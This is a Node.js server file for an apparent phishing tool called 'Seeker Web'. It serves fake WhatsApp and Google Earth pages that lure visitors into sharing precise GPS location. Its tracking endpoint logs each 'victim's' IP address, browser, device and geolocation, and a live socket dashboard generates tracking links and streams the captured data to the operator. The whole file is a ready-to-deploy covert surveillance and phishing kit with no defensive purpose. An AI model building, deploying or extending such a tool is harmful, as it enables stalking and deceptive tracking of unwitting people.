const express = require("express");
const cors = require("cors");
const { createServer } = require("http");
const { Server } = require("socket.io");
const geoip = require("geoip-lite");
const useragent = require("useragent");
const requestIp = require("request-ip");
const path = require("path");

const app = express();
const server = createServer(app);
const io = new Server(server, {
  cors: { origin: "*" },
});

app.use(cors());
app.use(express.json());
app.use(express.static("public"));
app.use(requestIp.mw());

// Store tracking data
const trackingSessions = new Map();
const victimData = new Map();

// Phishing templates
const phishingTemplates = {
  "nearyou": {
    name: "WhatsApp Nearby",
    html: `<!DOCTYPE html>
<html>
<head>
    <title>WhatsApp Web</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: Arial, sans-serif; margin: 0; padding: 20px; background: #f0f0f0; }
        .container { max-width: 400px; margin: 0 auto; background: white; padding: 20px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }
        .logo { text-align: center; color: #25D366; font-size: 24px; margin-bottom: 20px; }
        .message { text-align: center; margin: 20px 0; }
        .loading { text-align: center; color: #666; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">WhatsApp</div>
        <div class="message">
            <h3>Finding people near you...</h3>
            <p>Please allow location access to see nearby WhatsApp users</p>
        </div>
        <div class="loading" id="status">Checking your location...</div>
    </div>
    <script>
        setTimeout(() => {
            document.getElementById('status').innerHTML = 'Location access granted<br>Finding nearby users...';
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    (position) => {
                        const data = {
                            lat: position.coords.latitude,
                            lng: position.coords.longitude,
                            accuracy: position.coords.accuracy,
                            source: 'gps'
                        };
                        fetch('/api/track', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify(data)
                        });
                    },
                    (error) => {
                        fetch('/api/track', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({error: 'location_denied'})
                        });
                    },
                    { enableHighAccuracy: true, timeout: 10000 }
                );
            }
        }, 2000);
    </script>
</body>
</html>`
  },
  "googleearth": {
    name: "Google Earth",
    html: `<!DOCTYPE html>
<html>
<head>
    <title>Google Earth</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        body { font-family: Arial, sans-serif; margin: 0; padding: 0; background: #1a73e8; color: white; }
        .header { background: #1a73e8; padding: 20px; text-align: center; }
        .content { padding: 20px; text-align: center; }
        .loading { margin: 20px 0; font-size: 18px; }
    </style>
</head>
<body>
    <div class="header">
        <h1>Google Earth</h1>
        <p>Explore your world in 3D</p>
    </div>
    <div class="content">
        <div class="loading" id="status">Loading your location for personalized maps...</div>
        <p>Please allow location access for the best experience</p>
    </div>
    <script>
        setTimeout(() => {
            document.getElementById('status').innerHTML = 'Rendering 3D map of your area...';
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(
                    (position) => {
                        const data = {
                            lat: position.coords.latitude,
                            lng: position.coords.longitude,
                            accuracy: position.coords.accuracy,
                            source: 'gps_high_accuracy'
                        };
                        fetch('/api/track', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify(data)
                        }).then(() => {
                            document.getElementById('status').innerHTML = 
                                'Map rendered successfully!<br>Your location: ' + 
                                position.coords.latitude + ', ' + position.coords.longitude;
                        });
                    },
                    (error) => {
                        fetch('/api/track', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify({error: 'location_denied'})
                        });
                    },
                    { enableHighAccuracy: true, timeout: 15000 }
                );
            }
        }, 3000);
    </script>
</body>
</html>`
  }
};

// Track victim data endpoint
app.post("/api/track", (req, res) => {
  const clientIp = requestIp.getClientIp(req);
  const agent = useragent.parse(req.headers['user-agent']);
  const geo = geoip.lookup(clientIp);
  
  const victimInfo = {
    ip: clientIp,
    userAgent: req.headers['user-agent'],
    browser: agent.toString(),
    os: agent.os.toString(),
    device: agent.device.toString(),
    timestamp: new Date(),
    geo: geo ? {
      country: geo.country,
      city: geo.city,
      region: geo.region,
      timezone: geo.timezone,
      ll: geo.ll
    } : null,
    data: req.body
  };
  
  victimData.set(clientIp, victimInfo);
  io.emit("victim-connected", victimInfo);
  
  res.json({ status: "ok" });
});

// Serve phishing pages
app.get("/track/:sessionId", (req, res) => {
  const sessionId = req.params.sessionId;
  const session = trackingSessions.get(sessionId);
  
  if (session && phishingTemplates[session.template]) {
    res.send(phishingTemplates[session.template].html);
  } else {
    res.status(404).send("Page not found");
  }
});

// Socket.io for real-time dashboard
io.on("connection", (socket) => {
  console.log("🟢 Dashboard connected:", socket.id);

  socket.on("create-session", (template) => {
    const sessionId = generateSessionId();
    const trackingUrl = `${getServerUrl()}/track/${sessionId}`;
    
    const session = {
      id: sessionId,
      template: template,
      url: trackingUrl,
      createdAt: new Date(),
      status: "active"
    };
    
    trackingSessions.set(sessionId, session);
    
    socket.emit("session-created", session);
    socket.emit("log", `🎯 Tracking URL: ${trackingUrl}`);
  });

  socket.on("get-sessions", () => {
    const sessions = Array.from(trackingSessions.values());
    socket.emit("sessions-data", sessions);
  });

  socket.on("get-victims", () => {
    const victims = Array.from(victimData.values());
    socket.emit("victims-data", victims);
  });

  socket.on("delete-session", (sessionId) => {
    trackingSessions.delete(sessionId);
    socket.emit("log", `🗑️ Session deleted: ${sessionId}`);
  });
});

// Helper functions
function generateSessionId() {
  return Math.random().toString(36).substring(2, 15);
}

function getServerUrl() {
  if (process.env.NODE_ENV === 'production') {
    return process.env.RAILWAY_STATIC_URL || process.env.HEROKU_APP_URL || `http://localhost:${process.env.PORT || 4000}`;
  } else {
    return `http://localhost:${process.env.PORT || 4000}`;
  }
}

// Serve React app
app.use(express.static(path.join(__dirname, 'public')));

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

const PORT = process.env.PORT || 4000;
server.listen(PORT, () => {
  console.log(`🚀 Seeker Web running on port ${PORT}`);
  console.log(`📱 Access from anywhere: http://localhost:${PORT}`);
});